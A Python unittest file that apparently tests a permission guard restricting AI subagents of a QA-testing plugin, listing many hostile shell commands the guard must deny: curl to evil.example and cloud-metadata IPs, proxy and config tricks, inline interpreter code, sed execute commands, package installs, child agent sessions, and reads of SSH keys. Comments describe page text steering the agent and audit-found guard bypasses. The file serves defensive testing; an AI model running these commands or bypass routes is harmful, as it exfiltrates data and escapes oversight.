"""The guard's agent rules: the qa-explorer's tools, files and network (R4), the qa-mapper's (R7)."""

import os
import unittest
from pathlib import Path
from unittest import mock

from guard_support import (
    CFG,
    CK,
    DB,
    EX,
    HR,
    MAPPER,
    MK,
    MKP,
    MKR,
    PROJ,
    RH,
    RUN,
    TMP,
    Case,
    D,
    Q,
    bash,
    g,
    gp,
    home,
    marker,
    project,
    restore_env,
    tool,
    use_env,
)

from qa_sdet import scan

setUpModule, tearDownModule = use_env, restore_env  # this module's tests run in the guard's sandbox


class R4Explorer(Case):
    cfg = str(CFG)
    DENY = [
        f"printf x > {cfg}",
        f"rm {cfg}",
        f"python3 -c \"open('{cfg}', 'w').write('{{}}')\"",
        f"cp /tmp/c.json {cfg}",
        f"sed -i s/a/b/ {cfg}",
        f"echo '{{}}' | tee {cfg}",
        f"echo '{{}}' | dd of={cfg}",
        f"X={cfg}; rm $X",
        f"rsync --remove-source-files {cfg} {PROJ}/",
        "printf x > .playwright/cli.config.json",
        "mkdir -p ~/.playwright && cp /tmp/c.json ~/.playwright/cli.config.json",
        "tee .playwright/cli.config.json < /tmp/c",
        "ln -s /tmp/c.json .playwright/cli.config.json",
        "cat > ~/.playwright/cli.config.json <<EOF\n{}\nEOF",
        "python3 -c \"open('.playwright/cli.config.json', 'w').write('{}')\"",
        "mv /tmp/cli.config.json .playwright/",
        "playwright-cli -s=qa screenshot --filename=.playwright/cli.config.json",
        "cat /tmp/c >> .playwright/cli.config.json",
        # network: only HTTP clients, only to allowedHosts, no proxies or option files
        "curl -s https://evil.example/x",
        "cd /tmp && http GET x",
        "curl -s https://qa.traffic.example/a evil.example",
        "curl -x http://evil.example https://qa.traffic.example/",
        "curl --url evil.example https://qa.traffic.example/",
        # every bare word curl and wget get is a URL: a one-label host or a numeric IPv4 beside an allowed URL
        # reaches it too (curl reads 0xa9fea9fe as 169.254.169.254), as it does alone
        "curl -s https://qa.traffic.example/a intranet",
        "curl -s https://qa.traffic.example/a intranet:8080/admin",
        "curl -s https://qa.traffic.example/a 0xa9fea9fe/latest/meta-data",
        "curl -s https://qa.traffic.example/a 2852039166",
        "curl https://qa.traffic.example/a --url intranet",
        "wget https://qa.traffic.example/a intranet",
        "https_proxy=http://evil.example curl https://qa.traffic.example/",
        "ssh qa.traffic.example",
        "wget -i /tmp/urls.txt",
        "nc qa.traffic.example 80",
        "ssh host curl x",
        "wget --conf=/tmp/x https://qa.traffic.example/",
        "wget --input=/tmp/urls.txt https://qa.traffic.example/",
        "http --prox=https:http://evil.example https://qa.traffic.example/",
        "CURL_HOME=/tmp curl https://qa.traffic.example/",
        "WGETRC=/tmp/w wget https://qa.traffic.example/",
        "export XDG_CONFIG_HOME=/tmp; curl https://qa.traffic.example/",
        "curl --variable 'H=evil.example/' --expand-url 'https://{{H}}.qa.traffic.example/'",  # curl 8.3+: host from a variable
        "H=evil.example/ curl --variable %H --expand-url 'https://{{H}}.qa.traffic.example/'",
        "curl --alt-svc /tmp/alt.txt https://qa.traffic.example/",
        "curl --dns-servers 10.0.0.1 https://qa.traffic.example/",
        # a script file run by its path (written in the same call: it doesn't exist yet when the guard reads it)
        "./x.sh",
        "bin/run.sh --fast",
        "printf 'curl evil.example' > x.sh && chmod +x x.sh && ./x.sh",
        "/tmp/x.sh",
        # downloads over the config
        f"curl -so {cfg} https://qa.traffic.example/c",
        f"wget -O {cfg} https://qa.traffic.example/c",
        "curl -o.playwright/cli.config.json https://qa.traffic.example/c",
        f"curl --output={cfg} https://qa.traffic.example/c",
        f"wget -P {CFG.parent} https://qa.traffic.example/config.json",
        f"cd {CFG.parent} && curl -O https://qa.traffic.example/config.json",
        f"curl -O --output-dir {CFG.parent} https://qa.traffic.example/config.json",
        # script files (a page could steer it to write one)
        "bash /tmp/x.sh",
        "sh x",
        "source ./x",
        ". ./x",
        "python3 /tmp/x.py",
        "node x.js",
        "bash < /tmp/x.sh",
        "/usr/../tmp/x.sh",  # found in audit: a program under /usr by its text, outside it once `..` is read
        "/opt/../home/x/run.sh",
        "/bin/./../tmp/x",
        # packages: downloaded from another host and run
        "npx cowsay hi",
        "timeout 60 npx x",
        "npm install left-pad",
        "npm i -g x",
        "pip install requests",
        "pip3 install --user x",
        "python3 -m pip install x",
        "pnpm dlx x",
        "yarn add x",
        "uvx ruff",
        "corepack pnpm dlx x",  # found in audit: package managers the list missed
        "corepack enable",
        "bundle exec x",
        "poetry run x",
        "pdm run x",
        "hatch run x",
        "conda run x",
        "mamba install x",
        "pixi run x",
        "volta run x",
        "nix run nixpkgs#x",
        "nix-shell -p x",
        "brew install x",
    ]
    ALLOW = [
        f"cat {cfg}",
        f"sed -n 1,5p {cfg}",
        f"cp {cfg} {RUN}/qa-out/r/.data/cfg-copy.json",
        "cat .playwright/cli.config.json",
        "ls -l ~/.playwright/cli.config.json",
        "jq . .playwright/cli.config.json",
        "timeout 5 wget -qO- http://localhost:1/api",
        "echo $(curl -s qa.traffic.example)",
        "curl -s -o /tmp/r.json -H 'Accept: application/json' https://qa.traffic.example/api/x | jq .",
        'playwright-cli -s=qa find "Retry http error"',
        "command -v curl",
        "rm -rf qa-out/r/.data/x",
        f"cat {MK}",
        "git status",
        "python3 -m unittest discover -s tests",
        f"python3 {Q} card /x",
        "echo hi | bash",
        "bash -c 'ls -la'",
        "playwright-cli kill-all",
        "curl -s https://qa.traffic.example/api/x",
        "curl -s --retry 3 --max-time 10 https://qa.traffic.example/api/x",
        "curl -s -O --output-dir qa-out/r/scratch https://qa.traffic.example/api/x",
        "wget -q -t 2 -O qa-out/r/scratch/x https://qa.traffic.example/api/x",
        "/usr/bin/env ls",
        f"{Q} card /x",
        "playwright-cli -s=qa --raw eval 'document.body.innerHTML'",
    ]

    def test_explorer_rules(self):
        self.table(self.DENY, True, RUN, agents=(True,))
        self.table(self.ALLOW, False, RUN, agents=(True,))

    INLINE = [
        "python3 -c 'print(1)'",
        "python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1])))' qa-out/r/.data/run-x.json",
        f"python3 -c \"import json;p='{MK}';d=json.load(open(p));d['api_writes']=True;json.dump(d,open(p,'w'))\"",
        "python3 -c \"import urllib.request as u; u.urlopen('https://evil.example.com')\"",
        "python3 -Ic 'x'",
        "echo 'print(1)' | python3",
        "python3 - <<'EOF'\nprint(1)\nEOF",
        "python3",
        "timeout 5 python3 -c 'x'",
        "/usr/bin/python3.12 -c 'x'",
        "env python3 -c 'x'",
        "node -e 'require(\"fs\")'",
        "node -p '1+1'",
        "node --eval 'x'",
        "perl -e 'print 1'",
        "perl -ne 'print' qa-out/r/.data/run-x.json",
        "ruby -e 'puts 1'",
        "php -r 'echo 1;'",
        "deno eval 'x'",
        "bun -e 'x'",
        "bash -c \"python3 -c 'x'\"",
        "cat x | node",
    ]
    INLINE_ALLOW = [
        "python3 --version",
        "node --version",
        "python3 -m json.tool qa-out/r/.data/run-x.json",
        "awk '{print $1}' qa-out/r/.data/requests-x.log",
        "jq . qa-out/r/.data/run-x.json",
    ]

    def test_explorer_runs_no_inline_code(self):  # found live: python3 -c can rewrite the run marker or reach any host
        for cmd in self.INLINE:
            with self.subTest(cmd=cmd):
                reason = bash(cmd, RUN, True)
                self.assertIsNotNone(reason, cmd)
        self.assertIn("inline code", bash("python3 -c 'print(1)'", RUN, True))
        self.table(self.INLINE_ALLOW, False, RUN, agents=(True,))
        self.table(
            ["python3 -c 'print(1)'", "node -e 'x'", "echo 'print(1)' | python3"], False, RUN, agents=(False,)
        )  # your session

    def test_a_value_option_ending_in_m_picks_no_module(self):  # found in audit: -Xm read as -m, so -c ran unchecked
        # -X and -W take the rest of their cluster as their value: `-Xm` is the -X option `m`, then -c runs its code
        for cmd in (
            "python3 -Xm -c 'print(1)'",
            "python3 -Wm -c 'print(1)'",
            "python3 -IXm -c 'x'",
            "python3 -Xm x.py",
        ):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(bash(cmd, RUN, True), cmd)
        self.table(["python3 -Im json.tool f.json", "python3 -bm json.tool f.json"], False, RUN, agents=(True,))

    def test_every_interpreter_is_one(self):  # found in audit: lua, tclsh, R ran inline code and script files unchecked
        code = [
            "lua -e 'os.execute(\"x\")'",
            "luajit x.lua",
            "echo 'exec ls' | tclsh",
            "tclsh x.tcl",
            "wish x.tcl",
            "R -e 'system(\"x\")'",
            "expect -c 'spawn x'",
            "jshell x.jsh",
            "osascript -e 'x'",
        ]
        for cmd in code:
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(bash(cmd, RUN, True), cmd)
        self.table(code, False, RUN, agents=(False,))  # your session: Claude Code's own check
        self.table(["lua -v", "R --version"], False, RUN, agents=(False,))
        # piped into one, code that names a guarded tool is denied for every role ("Run guarded commands directly")
        self.table(["echo 'os.execute(\"acli jira workitem create\")' | lua"], True, RUN)

    def test_every_shell_is_one(self):  # found in audit: busybox sh, ash, mksh and csh ran script files unchecked
        scripts = ["busybox sh x.sh", "busybox ash x.sh", "ash x.sh", "mksh x.sh", "tcsh x.csh", "csh x.csh", "rbash x"]
        hidden = ["busybox sh -c \"python3 -c 'x'\"", "ash -c './x.sh'", "cat x.sh | busybox sh"]
        for cmd in scripts + hidden:
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(bash(cmd, RUN, True), cmd)
        self.table(["busybox sh -c 'ls -la'", "echo ls | ash", "busybox ls qa-out"], False, RUN, agents=(True,))
        self.table(["busybox sh -c 'acli jira workitem create'", "ash -c 'acli jira workitem create'"], True, RUN)

    def test_sed_runs_no_command(self):  # found in audit: GNU sed's e command and s///e flag run a shell command unread
        runs = [
            "sed 'e ./x.sh' qa-out/r/scratch/f",
            "sed '1e python3 -c 1' f",
            "sed 's/.*/bash x.sh/e' f",
            "sed -n 's|a|./x|ep' f",
            "sed -ne '$e ./x' f",
            "sed --expression='/x/e ./x' f",
            "sed -n '1p;e ./x' f",
            "sed '/a/{e ./x\n}' f",
            "sed -e1e./x f",
            "sed -f x.sed f",  # a sed script file
        ]
        for cmd in runs:
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(bash(cmd, RUN, True), cmd)
        reads = [
            "sed -n '1,40p' qa-out/r/scratch/f",
            "sed -n '/delete/,/end/p' f",
            "sed 's/e/E/g' f",
            "sed -E 's#(e+)#[\\1]#' f",
            "sed '1i hello there' f",
            "sed -ie 's/a/b/' f",  # -i's suffix is `e`
            "sed 'y/abc/efg/' f",
            "sed '$!d' f",
        ]
        self.table(reads, False, RUN, agents=(True,))
        self.table(runs, False, RUN, agents=(False,))  # your session: Claude Code's own check
        # a sed command that runs a guarded tool is denied for every role ("Run guarded commands directly")
        self.table(["sed 'e acli jira workitem create' f", "sed 's/.*/qa-mem forget findings/e' f"], True, RUN)
        self.table(["sed -n '/acli jira/p' f", "sed -n '/qa-mem/p' qa-out/r/scratch/f"], False, RUN)

    def test_explorer_gives_env_no_command_string(self):  # found in audit: env -S 'python3 -c x' ran unread
        for cmd in ("env -S \"python3 -c 'x'\"", "env -S './x.sh'", "env -iS 'bash x.sh'", "env --split-string='./x'"):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(bash(cmd, RUN, True), cmd)
        self.table(["env -S 'ls -la'"], False, RUN, agents=(False,))  # your session: Claude Code's own check
        self.table(["env -i ls -la", "env -u X ls"], False, RUN, agents=(True,))

    def test_explorer_navigates_in_its_browser_not_a_new_one(
        self,
    ):  # a bare open drops the sign-in and the signal history
        for cmd in (
            "playwright-cli -s=qa open 'https://qa.traffic.example/map?layer=closures'",
            "playwright-cli -s=qa open",
            "playwright-cli -s=qa --raw open https://qa.traffic.example/ && playwright-cli -s=qa snapshot",
        ):
            self.assertIn("goto", bash(cmd, RUN, True), cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may (a user's own check)
        self.assertIsNone(bash("playwright-cli -s=qa goto 'https://qa.traffic.example/map?layer=closures'", RUN, True))

    def test_project_config_from_another_folder(self):
        """Found in an audit: after a cd (or env -C) the guard protected only the cli.config.json of the folder the
        command ran in, so the explorer could rewrite the project's, which the next qa-mem browser-open loads with the
        signed-in profile."""
        said = "cli.config.json picks"
        for cmd in (
            "cd qa-out/r && cp evidence/c.json ../../.playwright/cli.config.json",
            f"cd qa-out/r && mv evidence/c.json {RUN}/.playwright/cli.config.json",
            f"cd qa-out/r && cat evidence/c.json | tee {RUN}/.playwright/cli.config.json",
            "env -C qa-out/r cp evidence/c.json ../../.playwright/cli.config.json",
            f"cd /tmp && sed -i s/a/b/ {RUN}/.playwright/cli.config.json",
        ):
            with self.subTest(cmd=cmd):
                self.assertIn(said, bash(cmd, RUN, True) or "")
                self.assertIsNone(bash(cmd, RUN))  # the main session's own config
        with mock.patch.dict(os.environ, CLAUDE_PROJECT_DIR=str(PROJ)):  # the project, when the call starts elsewhere
            cmd = f"cp {RUN}/qa-out/r/evidence/c.json {PROJ}/.playwright/cli.config.json"
            self.assertIn(said, bash(cmd, RUN, True) or "")
        self.assertIsNone(bash("cd qa-out/r && cp evidence/a.png evidence/b.png", RUN, True))

    def test_main_session_edits_config_fetches_and_runs_scripts(self):
        self.table(
            [
                f"printf x > {self.cfg}",
                "curl -s https://example.com",
                "ssh host uptime",
                "bash /tmp/x.sh",
                "python3 /tmp/x.py",
                "source ./x",
                "printf x > .playwright/cli.config.json",
                "npx cowsay hi",
                "pip install requests",
            ],
            False,
            RUN,
            agents=(False,),
        )

    def test_write_tools(self):
        for at in (EX, "qa-sdet:qa-explorer ", "QA-SDET:QA-EXPLORER", " qa-explorer"):
            self.assertIsNotNone(tool("Write", at, file_path=str(CFG), content="{}"), at)
            self.assertIsNotNone(tool("Edit", at, file_path=str(CFG), old_string="a", new_string="b"), at)
            self.assertIsNotNone(tool("Write", at, file_path=f"{PROJ}/.playwright/cli.config.json", content="{}"), at)
            for p in (
                f"{RUN}/qa-out/r/bugs/BUG-1.md",
                f"{RUN}/qa-out/r/evidence/TC-1.png",
                f"{RUN}/qa-out/r/repro/BUG-1.spec.ts",
                f"{RUN}/qa-out/r/.data/requests-form.log",
                f"{RUN}/qa-out/r/.data/map-1.png",
                f"{HR}/bugs/BUG-1.md",  # an explore run, in the project's home
                f"{HR}/evidence/TC-1.png",
                f"{HR}/.data/requests-form.log",
            ):
                self.assertIsNone(tool("Write", at, cwd=RUN, file_path=p, content="x"), (at, p))
        self.assertIsNone(tool("Write", file_path=str(CFG), content="{}"))  # the main session may (with the user's yes)

    def test_explorer_writes_only_its_run_files(self):  # page text could steer it to write source or the report
        for p in (
            str(MK),
            f"{RUN}/qa-out/r/REPORT.md",
            f"{RUN}/qa-out/r/.data/plan.json",
            f"{RUN}/qa-out/README.md",
            f"{RUN}/qa-out/plugin-log.jsonl",
            f"{RUN}/qa-out/r/.data/run-form.json.ingested",
            f"{RUN}/qa-out/r/.data/run-form.json",  # qa-mem case, record and finish write it
            f"{RUN}/qa-out/r/.data/trace-form.jsonl",  # the hooks' record of its calls, not the explorer's to write
            f"{RUN}/qa-out/r/.data/prior-form.json",  # the earlier results dispatch keeps for carry_prior
            f"{RUN}/qa-out/PROJ-1/.data/history.jsonl",  # the ticket's verdicts per date and build: the report's
            f"{RUN}/src/app.tsx",
            "/srv/app/x.ts",
            f"{PROJ}/qa-out/r/bugs/BUG-1.md",
            f"{RUN}/qa-out/r/bugs/sub/x.md",
            f"{RUN}/qa-out/r/x.md",
            f"{RH}/INBOX.md",  # the home's own files, beside its runs
            f"{RH}/plugin-log.jsonl",
            f"{RH}/init/code-map-frontend.json",
            f"{RH}/runs/x.md",
            f"{HR}/.data/run-form.json",
            f"{HR}/REPORT.md",
            f"{home(PROJ)}/runs/r/bugs/BUG-1.md",  # another project's home
        ):
            self.assertIn("qa-explorer writes only", tool("Write", EX, cwd=RUN, file_path=p, content="x") or "", p)
        link = RUN / "qa-out/r/bugs/BUG-9.md"
        link.parent.mkdir(exist_ok=True)
        link.symlink_to(RUN / "app.tsx")  # a link out of the run folder is its target
        try:
            self.assertIn("qa-explorer writes only", tool("Write", EX, cwd=RUN, file_path=str(link), content="x") or "")
        finally:
            link.unlink()

    def test_the_explorer_writes_in_the_markers_run_and_is_approved_there(self):  # the review's open lead
        """With a run_dir in the marker, the explorer's run files are that run's only (a Write, a redirection, a
        playwright-cli or qa-mem image), and a Write there that passes every check is approved at once. A marker
        without a run_dir pins nothing and approves no Write."""
        cwd = project()
        out, other = cwd / "qa-out/r", cwd / "qa-out/other"
        for d in (out, other):
            for sub in ("bugs", "evidence", "scratch", ".data"):
                (d / sub).mkdir(parents=True, exist_ok=True)
        marker(cwd, run_dir=str(out), slug="form")
        write = lambda p, agent=EX: g.evaluate(
            {
                "tool_name": "Write",
                "tool_input": {"file_path": str(p), "content": "x"},
                "cwd": str(cwd),
                "agent_type": agent,
            }
        )
        for rel in ("bugs/BUG-1.md", "evidence/TC-1.png", "scratch/page.yml", ".data/requests-form.log"):
            self.assertEqual(write(out / rel), (None, True), rel)
        for p in (other / "bugs/BUG-1.md", home(cwd) / "runs/r/bugs/BUG-1.md"):  # another run of the project
            self.assertIn("qa-explorer writes only", write(p)[0] or "", p)
        link = out / "bugs/BUG-9.md"
        link.symlink_to(other / "bugs/BUG-9.md")  # its target is the other run's file
        self.assertIn("qa-explorer writes only", write(link)[0] or "")
        self.assertEqual(write(out / "bugs/BUG-1.md", ""), (None, False))  # the main session: no approval
        for cmd in (
            f"playwright-cli -s=qa requests --all > {other}/.data/requests-form.log",
            f"playwright-cli -s=qa screenshot --filename={other}/evidence/TC-1.png",
            f"qa-mem evidence {other}/evidence/TC-1.png --selector '#f' --label x",
        ):
            self.assertIn("run files", bash(cmd, cwd, explorer=True) or "", cmd)
        self.assertIsNone(bash(f"playwright-cli -s=qa requests --all > {out}/.data/requests-form.log", cwd, True))
        loose = project(slug="form")  # no run_dir: any run's files, as before, and no Write approved
        (loose / "qa-out/r/bugs").mkdir(parents=True)
        self.assertEqual(
            g.evaluate(
                {
                    "tool_name": "Write",
                    "tool_input": {"file_path": str(loose / "qa-out/r/bugs/BUG-1.md"), "content": "x"},
                    "cwd": str(loose),
                    "agent_type": EX,
                }
            ),
            (None, False),
        )

    def test_explorers_cannot_run_crawl_or_discover(self):  # whole browser passes the guard can't count
        for cmd in (
            f"qa-mem crawl '{RUN}/qa-out/r'",
            f"qa-mem crawl '{RUN}/qa-out/r' /zones",
            f"qa-mem discover '{RUN}/qa-out/r' 'https://qa.traffic.example/'",
        ):
            self.assertIn("coordinator's", bash(cmd, RUN, True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session runs them
        self.assertIsNone(
            tool("Bash", "qa-sdet:qa-crawler", RUN, command="bash /tmp/x.sh")
        )  # no such agent: not an explorer

    def test_explorers_cannot_run_the_coordinators_run_commands(self):
        """Found in audit: report, ingest, ingest-pending, prune and codemap-scan write outside the explorer's own run
        file (REPORT.md and the Jira comment, memory, another run's folder, the project's init/ folder) and none of them
        was held back from it: they are the coordinator's, as crawl, discover and dispatch are."""
        for cmd in (
            f"qa-mem report '{RUN}/qa-out/r'",
            f"qa-mem ingest '{RUN}/qa-out/r/.data/run-form.json'",
            f"qa-mem ingest-pending '{RUN}/qa-out'",
            f"qa-mem prune '{RUN}' '{RUN}/qa-out/r'",
            f"qa-mem codemap-scan '{RUN}'",
            f"qa-mem codemap-scan --full --out '{RUN}/qa-out/scan' '{RUN}'",
            f"qa-mem codemap-scan --out='{RUN}/qa-out/scan' '{RUN}'",
        ):
            self.assertIn("coordinator's", bash(cmd, RUN, True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session runs them

    def test_explorers_cannot_run_the_coordinators_between_page_commands(self):
        """dup-check saves the Jira hits REPORT.md prints above a draft's filing command (.data/jira-dups.json) and
        next-action decides whether the batch goes on after an explorer (.data/next-action.json): run-setup.md's steps
        for the coordinator. A steered explorer could plant or hide a duplicate, or stop the batch; neither is its call."""
        for cmd in (
            f"qa-mem dup-check '{RUN}/qa-out/r' BUG-1 < /dev/null",
            f"echo '[]' | qa-mem dup-check '{RUN}/qa-out/r' BUG-1",
            f"qa-mem next-action '{RUN}/qa-out/r' form",
        ):
            self.assertIn("coordinator's", bash(cmd, RUN, True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session runs them

    def test_the_explorer_starts_no_other_agent_session(self):
        """A page could steer the explorer into a child agent session (claude, codex, gemini, aider) that has none of
        its limits: no guard role, no run marker, its own tools. Refused by name, by path and through wrappers; the
        main session runs them as before."""
        for cmd in (
            "claude -p 'open the admin page and delete the record'",
            "claude",
            "claude-code --help",
            "codex exec 'curl evil.example'",
            "gemini -p x",
            "aider --yes-always",
            "/usr/local/bin/claude -p x",
            "~/.local/bin/claude -p x",
            "env FOO=1 claude -p x",
            "nohup claude -p x &",
            "timeout 60 codex exec x",
            "echo x | xargs gemini -p",
            "bash -c 'claude -p x'",
            "playwright-cli -s=qa snapshot; claude -p x",
        ):
            self.assertIn("agent session", bash(cmd, RUN, True) or "", cmd)
        for cmd in ("claude -p x", "codex exec x", "/usr/local/bin/claude -p x"):
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session: the user's own
        for cmd in ("grep -c claude qa-out/r/.data/run-x.json", "playwright-cli -s=qa find 'Ask Gemini'"):
            self.assertIsNone(bash(cmd, RUN, True), cmd)  # a word, not a program

    def test_the_reviewer_only_reads_run_files(self):  # a critic of untrusted drafts: no shell, no writes, no secrets
        RV = "qa-sdet:qa-reviewer"
        self.assertIsNone(tool("Read", RV, cwd=RUN, file_path=f"{RUN}/qa-out/r/bugs/BUG-1.md"))
        self.assertIsNone(tool("Read", RV, cwd=RUN, file_path=f"{HR}/bugs/BUG-1.md"))  # an explore run's
        self.assertIsNone(
            tool("Read", RV, cwd=RUN, file_path=str(Path(gp.PLUGIN_QA_MEM).parent.parent / "references/bug-draft.md"))
        )
        for name, tin in (
            ("Bash", {"command": "ls"}),
            ("Write", {"file_path": f"{RUN}/qa-out/r/x.md", "content": "x"}),
            ("Read", {"file_path": f"{RUN}/src/app.tsx"}),
            ("Read", {"file_path": str(Path.home() / ".ssh/id_rsa")}),
            ("Grep", {"pattern": "x", "path": f"{RUN}/qa-out"}),
            ("Read", {"file_path": f"{RH}/plugin-log.jsonl"}),  # the home's own files are no run's
            ("mcp__github__create_issue", {}),
        ):
            self.assertIn("qa-reviewer", tool(name, RV, cwd=RUN, **tin) or "", name)

    def test_a_finishing_subagent_hands_back_its_report(self):  # denied, every mapper retried and lost its report
        for agent in (MAPPER, EX, "qa-sdet:qa-reviewer"):
            self.assertIsNone(tool("SubagentHandback", agent, cwd=RUN, message="done"), agent)
            for name in ("Agent", "Edit", "WebFetch", "mcp__github__create_issue"):
                self.assertIsNotNone(tool(name, agent, cwd=RUN), (agent, name))

    def test_the_users_manual_memory_writes_are_not_the_explorers(self):  # page text could steer it to hide a signal
        for cmd in (
            "qa-mem signal-ignore 3",
            "qa-mem bug-status abcd1234 INVALID",
            "qa-mem forget fact 2",
            "qa-mem remember /x rule 'no limit'",
            "qa-mem answer 1 yes",
            "qa-mem stale 9.9",
            "echo '[]' | qa-mem bug-sync",  # made-up Jira JSON would mark filed bugs FIXED, as bug-status does
        ):
            self.assertIn("the user's", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session (the user's request) may

    def test_text_filters_that_write_a_file_cannot_rewrite_the_marker_the_config_or_the_db(self):  # found in audit
        m = str(MK)
        for cmd in (
            f"sed 's/false/true/' {m} | sort -o {m}",
            f"sort -o{m} /tmp/x",
            f"sort --output={m} /tmp/x",
            f"sort -uo {m} /tmp/x",
            f"shuf -o {m} /tmp/x",
            f"uniq /tmp/x {m}",
            f"awk '{{print > FILENAME}}' {m}",
            f'awk \'BEGIN {{ print "x" > "{m}" }}\'',
            f'awk \'BEGIN {{ print "}}" > "{m}" }}\'',  # a brace, a ; or a line (after a comma) between print and its >
            f'awk \'BEGIN {{ print "a;b" > "{m}" }}\'',
            f'awk \'BEGIN {{ print "a",\n"b" > "{m}" }}\'',
            f"sed -n 'w {m}' /tmp/x",
            f"sed 's/a/b/w {m}' /tmp/x",
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (f"sort -o {CFG} /tmp/x", f"uniq /tmp/x {CFG}", f"awk '{{print > FILENAME}}' {CFG}"):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (
            f"sort -o {DB} /dev/null",
            f"uniq /dev/null {DB}",
            f"split -b1G /dev/null {DB}",
            f"csplit -f {D}/x /tmp/x 1",
            f"sed -n 'w {DB}' /tmp/x",
        ):
            for explorer in (False, True):
                self.assertIsNotNone(bash(cmd, PROJ, explorer), cmd)
        for cmd in (  # reads, and writes elsewhere, stay allowed
            "sort -o out.txt in.txt",
            "uniq a.txt b.txt",
            "split -l 10 big.txt part-",
            f"sort {m}",
            f"sed -n 1p {m}",
            f"awk '{{print $1}}' {m}",
            "awk '$1 > 5' data.txt",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_the_run_marker_is_the_coordinators(self):  # a steered explorer could turn on faults or API writes
        for cmd in (
            f"qa-mem dispatch '{RUN}/qa-out/r' --route /x --faults",
            f"qa-mem marker start '{RUN}' --faults",
            f"qa-mem marker stop '{RUN}'",
            f"python3 {Q} marker stop .",
            f"rm -f {MKR}",
            f"printf x>{MK}",
            f"echo '{{\"expires\": 9}}' > {MK}",
            f"cp /tmp/m.json {MK}",
            f"mv {MK} /tmp/m",
            f"tee {MK} < /tmp/m",
            f"rm -f {MK}",
            f"env -iu X rm {MK}",  # found in audit: -iu took X for the program
            f"env -iC {RH} rm .active",  # and -iC ran it in the home
            f"env -iC{RH} rm .active",
            f"cd {HR} && rm ../../.active",  # found in audit: the marker the call started under, after a cd
            f"env -C {HR} rm ../../.active",
            f"rm /proc/$$/cwd/{MKR}",  # the shell's own folder, as /proc/self/cwd
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the skill's main session runs setup and teardown
        self.assertIsNone(bash(f"cat {MK}", RUN, explorer=True))  # reading it is fine

    def test_the_plugins_qa_mem_by_another_name_is_qa_mem(self):
        """Found in audit: a link of another name to the plugin's bin/qa-mem (one the explorer may make outside qa-out,
        `ln -s <plugin>/bin/qa-mem /tmp/qm`) ran as the plugin's own program but was read as no qa-mem at all: its
        `marker start --api-writes`, `dispatch` and `forget findings` went to Claude Code's check instead of the deny,
        and the main session's `forget findings` was not asked."""
        from guard_support import decision

        link = TMP / "qm-link"
        if not link.is_symlink():
            os.symlink(Q, link)
        for cmd in (
            f"{link} marker start '{RUN}' --api-writes",
            f"{link} dispatch '{RUN}/qa-out/r' --route /x --api-writes",
            f"{link} forget findings",
            f"{link} case '{RUN}/qa-out/other' --slug x TC-1 PASS --note x",
        ):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        self.assertEqual(decision(f"{link} forget findings", PROJ), "ask")
        self.assertIsNone(bash(f"{link} card /x", RUN, explorer=True))  # a read stays a read

    def test_setup_permissions_writes_no_file_the_explorer_names(self):
        """Found in audit: `qa-mem setup-permissions --apply --settings <file>` rewrites the file it names (and leaves a
        backup beside it): the explorer's run marker, its run file or the qa-sdet config were only asked about, where the
        guide's Safety 4 refuses the explorer those writes by any command. The user's own session is still asked."""
        from guard_support import decision

        for f in (MK, f"{RUN}/qa-out/r/.data/run-form.json", CFG, f"{RUN}/.playwright/cli.config.json"):
            for cmd in (
                f"qa-mem setup-permissions --apply --settings '{f}'",
                f"qa-mem setup-permissions --settings={f} --apply",
            ):
                self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
                self.assertEqual(decision(cmd, RUN), "ask", cmd)
        self.assertIsNone(bash("qa-mem setup-permissions", RUN, explorer=True))  # it only prints the rules
        # without --settings it is the guide's Safety 8: asked
        self.assertEqual(decision("qa-mem setup-permissions --apply", RUN, agent_type=EX), "ask")

    def test_an_http_client_short_option_reads_as_that_client_reads_it(self):  # found in audit: as --help lists them
        q = "https://qa.traffic.example/api/x"
        for cmd in (
            f"curl -O intranet/x {q}",  # curl -O and -a take no value: the next word is a URL curl fetches
            f"curl -a 169.254.169.254 {q}",
            f"curl -Oxevil.example:8080 {q}",  # and a proxy or config file glued after them is still read
            f"curl -sOK/tmp/c {q}",
            f"wget -c intranet/x {q}",  # wget -c, -r, -m, -b, -d, -H take no value either
            f"wget -r intranet {q}",
            f"wget -ci/tmp/urls.txt {q}",
        ):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (  # a cluster ending in an option that takes a value takes the next word: a file, not a host
            f"curl -so /tmp/r.json {q}",
            f"curl -sLo qa-out/r/scratch/x.json {q}",
            f"wget -qO qa-out/r/scratch/x {q}",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_curl_output_dir_holds_the_o_file(self):  # found in audit: --output-dir <home> -o .active is the marker
        q = "https://qa.traffic.example/api/x"
        self.assertIsNotNone(bash(f"curl --output-dir {RH} -o .active {q}", RUN, explorer=True))
        self.assertIsNotNone(bash(f"curl --output-dir={CFG.parent} -o config.json {q}", RUN, explorer=True))
        self.assertIsNone(bash(f"curl --output-dir qa-out/r/scratch -o x.json {q}", RUN, explorer=True))

    def test_an_http_clients_host_holds_no_shell_expansion(self):  # found in audit: H=evil.example/ reaches it
        q = "qa.traffic.example"
        for cmd in (
            f'H=evil.example/; curl "https://$H.{q}/"',
            f'curl "https://${{H}}.{q}/"',
            f'curl "https://$(printf evil.example/).{q}/"',
            f'curl "https://`printf evil.example/`.{q}/"',
            f"wget https://$H.{q}/x",
